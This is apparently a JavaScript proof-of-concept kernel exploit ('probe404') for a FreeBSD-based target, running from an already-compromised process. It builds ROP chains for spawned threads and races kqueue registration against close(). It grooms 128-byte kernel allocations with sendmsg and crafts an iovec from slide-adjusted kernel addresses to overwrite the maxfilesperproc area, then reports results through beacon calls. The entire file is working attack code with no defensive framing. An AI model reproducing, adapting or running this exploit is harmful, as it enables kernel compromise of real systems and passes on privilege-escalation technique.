// probe404 — threads with stack_size 0x400 (0x200 was rejected) — 7 holders + diag (8 threads), diag created first — diagnostic thread does the whole timely sequence itself:
//   armC(kqC) -> close(kqC) -> wake 8 holder threads -> armD(kqD)
//   -> sleep 20 ms -> poll kqD -> store count
// Holders block on the gate; after the wake they sendmsg and hold 8 zone-128
// chunks. The main only spawns and polls maxfilesperproc.
//
// This removes both failure modes seen so far: no main-thread armD (hang) and
// no gated/delayed armD (pollD always 0).
const SYS = { kqueue: 362, kevent: 363, close: 6, socket: 97, socketpair: 135, setsockopt: 105, sendto: 133, sendmsg: 28, recvfrom2: 29, nanosleep: 240, poll: 209 };
const K = 700, M = 64, BASE_NS = 100000, NH = 7, A_FIXED = 1800;
const P404_SOL_SOCKET = 0xffff, P404_SO_SNDBUF = 0x1001, P404_SO_SNDTIMEO = 0x1005, P404_MSG_DONTWAIT = 0x80;
const P404_THUNK0 = 0xffffffff80472868n, P404_MAXF0 = 0xffffffff83b60428n;
const P404_BIG = 129, P404_VAL = 128, P404_SLIDE = 0x5e220000n;
let ch = 0, tsArr = 0, chOri = 0, evbuf = 0, tsLong = 0;
let sv = 0, iov = 0, msg = 0, sndbuf = 0, timeo = 0;
let sleep50 = 0, sleep20 = 0, parkTs = 0, buf8 = 0, wakebuf = 0, gatefds = 0;
let pbig = 0, sDiag = 0, sArmD = 0, sArmC = 0, sClose = 0;
let kqA = -1, kqC = -1, kqD = -1, sv0 = -1, sv1 = -1, gateRd = -1, gateWr = -1;
let basePoll = -2, post129 = -2, post129e = -1, late129 = -2, late129e = -1;
let helperRet = -2, dArmC = -2, dClose = -2, dArmD = -2, dPoll = -2;
const thParams = [];
const dParam = { p: 0 };
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillBurst() {
  const a = A_FIXED;
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64Safe(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function frac64Safe(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function buildIov() {
  const thunk = P404_THUNK0 + P404_SLIDE;
  const target = P404_MAXF0 + P404_SLIDE;
  const cancel = ((1n << 64n) - thunk + 1n) & 0xffffffffffffffffn;
  const low = BigInt(ch) & 0xffffn;
  const off = Number((BigInt(P404_VAL) - low) & 0xffffn);
  const pend = ch + off;
  for (let j = 0; j < 7; j++) { write64(iov + j * 16, 0n); write64(iov + j * 16 + 8, 0n); }
  write64(iov + 0 * 16, ch);     write64(iov + 0 * 16 + 8, cancel);
  write64(iov + 5 * 16, pend);   write64(iov + 5 * 16 + 8, thunk);
  write64(iov + 6 * 16, target); write64(iov + 6 * 16 + 8, 0n);
  write64(msg + 0x00, 0n); write32(msg + 0x08, 0);
  write64(msg + 0x10, iov); write64(msg + 0x18, 7n);
  write64(msg + 0x20, 0n); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
}
function buildBig() {
  for (let i = 0; i < P404_BIG; i++) {
    write32(pbig + i * 8, 0xffffffff);
    write32(pbig + i * 8 + 4, 0);
  }
}
function gateRead(t, hb) {
  hb.push(t.pop_rax); hb.push(SYS.recvfrom2);
  hb.push(t.pop_rdi); hb.push(gateRd);
  hb.push(t.pop_rsi); hb.push(buf8);
  hb.push(t.pop_rdx); hb.push(1);
  hb.push(t.pop_rcx); hb.push(0);
  hb.push(t.pop_r8); hb.push(0);
  hb.push(t.pop_r9); hb.push(0);
  hb.push(t.syscall_wrapper);
}
function park(t, hb, hH) {
  const at = hb.length;
  hb.push(t.pop_rax); hb.push(SYS.nanosleep);
  hb.push(t.pop_rdi); hb.push(parkTs);
  hb.push(t.pop_rsi); hb.push(0);
  hb.push(t.syscall_wrapper);
  hb.push(t.pop_rsp); hb.push(hH + at * 8);
}
function makeThread(t, body) {
  const st = malloc(0x800);
  const param = malloc(0x68);
  const tl = malloc(0x40);
  const ct = malloc(8);
  const pt = malloc(8);
  const hH = st + 0x400;
  const hb = [];
  hb.push(t.pop_rax); hb.push(t.ret);
  body(hb, hH);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(param + 0x00, t.pop_rax);
  write64(param + 0x10, st);
  write64(param + 0x18, 0x400);
  write64(param + 0x20, tl);
  write64(param + 0x30, ct);
  write64(param + 0x38, pt);
  return param;
}
function buildThreads(t) {
  for (let k = 0; k < NH; k++) {
    thParams.push(makeThread(t, (hb, hH) => {
      gateRead(t, hb);
      hb.push(t.pop_rax); hb.push(SYS.sendmsg);
      hb.push(t.pop_rdi); hb.push(sv0);
      hb.push(t.pop_rsi); hb.push(msg);
      hb.push(t.pop_rdx); hb.push(0);
      hb.push(t.syscall_wrapper);
      park(t, hb, hH);
    }));
  }
  dParam.p = makeThread(t, (hb, hH) => {
    // armC
    hb.push(t.pop_rax); hb.push(SYS.kevent);
    hb.push(t.pop_rdi); hb.push(kqC);
    hb.push(t.pop_rsi); hb.push(ch);
    hb.push(t.pop_rdx); hb.push(K);
    hb.push(t.pop_rcx); hb.push(0);
    hb.push(t.pop_r8); hb.push(0);
    hb.push(t.pop_r9); hb.push(0);
    hb.push(t.syscall_wrapper);
    hb.push(t.pop_rdi); hb.push(sArmC); hb.push(t.store_rax);
    // close
    hb.push(t.pop_rax); hb.push(SYS.close);
    hb.push(t.pop_rdi); hb.push(kqC);
    hb.push(t.syscall_wrapper);
    hb.push(t.pop_rdi); hb.push(sClose); hb.push(t.store_rax);
    // wake holders
    hb.push(t.pop_rax); hb.push(SYS.sendto);
    hb.push(t.pop_rdi); hb.push(gateWr);
    hb.push(t.pop_rsi); hb.push(wakebuf);
    hb.push(t.pop_rdx); hb.push(NH);
    hb.push(t.pop_rcx); hb.push(0);
    hb.push(t.pop_r8); hb.push(0);
    hb.push(t.pop_r9); hb.push(0);
    hb.push(t.syscall_wrapper);
    // armD
    hb.push(t.pop_rax); hb.push(SYS.kevent);
    hb.push(t.pop_rdi); hb.push(kqD);
    hb.push(t.pop_rsi); hb.push(chOri);
    hb.push(t.pop_rdx); hb.push(M);
    hb.push(t.pop_rcx); hb.push(0);
    hb.push(t.pop_r8); hb.push(0);
    hb.push(t.pop_r9); hb.push(0);
    hb.push(t.syscall_wrapper);
    hb.push(t.pop_rdi); hb.push(sArmD); hb.push(t.store_rax);
    // sleep 20ms
    hb.push(t.pop_rax); hb.push(SYS.nanosleep);
    hb.push(t.pop_rdi); hb.push(sleep20);
    hb.push(t.pop_rsi); hb.push(0);
    hb.push(t.syscall_wrapper);
    // pollD
    hb.push(t.pop_rax); hb.push(SYS.kevent);
    hb.push(t.pop_rdi); hb.push(kqD);
    hb.push(t.pop_rsi); hb.push(0);
    hb.push(t.pop_rdx); hb.push(0);
    hb.push(t.pop_rcx); hb.push(evbuf);
    hb.push(t.pop_r8); hb.push(M);
    hb.push(t.pop_r9); hb.push(0);
    hb.push(t.syscall_wrapper);
    hb.push(t.pop_rdi); hb.push(sDiag); hb.push(t.store_rax);
    park(t, hb, hH);
  });
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chOri = malloc(M * 0x20);
  evbuf = malloc(M * 0x20);
  tsLong = malloc(16);
  sv = malloc(8); iov = malloc(112); msg = malloc(0x30);
  sndbuf = malloc(8); timeo = malloc(16);
  sleep50 = malloc(16); sleep20 = malloc(16); parkTs = malloc(16);
  buf8 = malloc(8); wakebuf = malloc(16); gatefds = malloc(8);
  pbig = malloc(P404_BIG * 8);
  sDiag = malloc(8); sArmD = malloc(8); sArmC = malloc(8); sClose = malloc(8);
  write32(sndbuf, 1024);
  write64(timeo, 5n); write64(timeo + 8, 0n);
  write64(sleep50, 0n); write64(sleep50 + 8, 50000000n);
  write64(sleep20, 0n); write64(sleep20 + 8, 20000000n);
  write64(parkTs, 100n); write64(parkTs + 8, 0n);
  for (let i = 0; i < 16; i++) write8(wakebuf + i, 0x41);
  setTs(tsLong, 99, 0n);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'socketpair' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, gatefds], tag: 'gatesp' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    return [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P404_SOL_SOCKET, P404_SO_SNDBUF, sndbuf, 4], tag: 'sndbuf' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P404_SOL_SOCKET, P404_SO_SNDTIMEO, timeo, 16], tag: 'sndtimeo' },
      { rax: SYS.sendto, address: t.syscall_wrapper, args: [sv0, ch, 0x8000, P404_MSG_DONTWAIT, 0, 0], tag: 'fillbig' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    buildBig();
    return [
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P404_BIG, 0], tag: 'basePoll' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    fillBurst(); buildIov(); fillkev(chOri, M, 0x7000, tsLong);
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    if (thParams.length === 0) buildThreads(t);
    const plan = [];
    plan.push({ address: thrNew, args: [dParam.p, 0x68], tag: 'thrD' });
    for (let k = 0; k < NH; k++) plan.push({ address: thrNew, args: [thParams[k], 0x68], tag: 'thr' + k });
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep50, 0], tag: 'sleep' });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 4) {
    buildBig();
    return [
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P404_BIG, 0], tag: 'post129' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, P404_BIG, 0], tag: 'late129' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  const slot = (a) => { try { return read_uint32(read_memory(a, 4, 's'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC = num(v[2]); kqD = num(v[3]);
    try {
      sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0);
      gateRd = read_uint32(read_memory(gatefds, 4, 's'), 0); gateWr = read_uint32(read_memory(gatefds + 4, 4, 's'), 0);
    } catch (x) {}
    return false;
  }
  if (R === 1) return false;
  if (R === 2) {
    basePoll = num(v[1]);
    beacon('P404CAL', `basePoll129=${basePoll}|slide=0x${P404_SLIDE.toString(16)}`);
    return false;
  }
  if (R === 3) {
    helperRet = num(v[1]);
    return false;
  }
  if (R === 4) {
    post129 = num(v[1]);
    const ep = v[2]; if (ep !== null && ep !== undefined) post129e = errnoAt(ep);
    dArmC = slot(sArmC); dClose = slot(sClose); dArmD = slot(sArmD); dPoll = slot(sDiag);
    beacon('P404P', `post129=${post129}/${post129e}|diag=${dArmC}/${dClose}/${dArmD}/${dPoll}|helper=${helperRet}|sv=${sv0},${sv1}|gate=${gateRd},${gateWr}`);
    return false;
  }
  late129 = num(v[1]);
  const ep = v[2]; if (ep !== null && ep !== undefined) late129e = errnoAt(ep);
  beacon('P404LATE', `late129=${late129}/${late129e}`);
  return false;
}
function poc_finish() {
  beacon('P404', `slide=0x${P404_SLIDE.toString(16)}|base=${basePoll}|diag=${dArmC}/${dClose}/${dArmD}/${dPoll}|post129=${post129}/${post129e}|late=${late129}/${late129e}`);
}
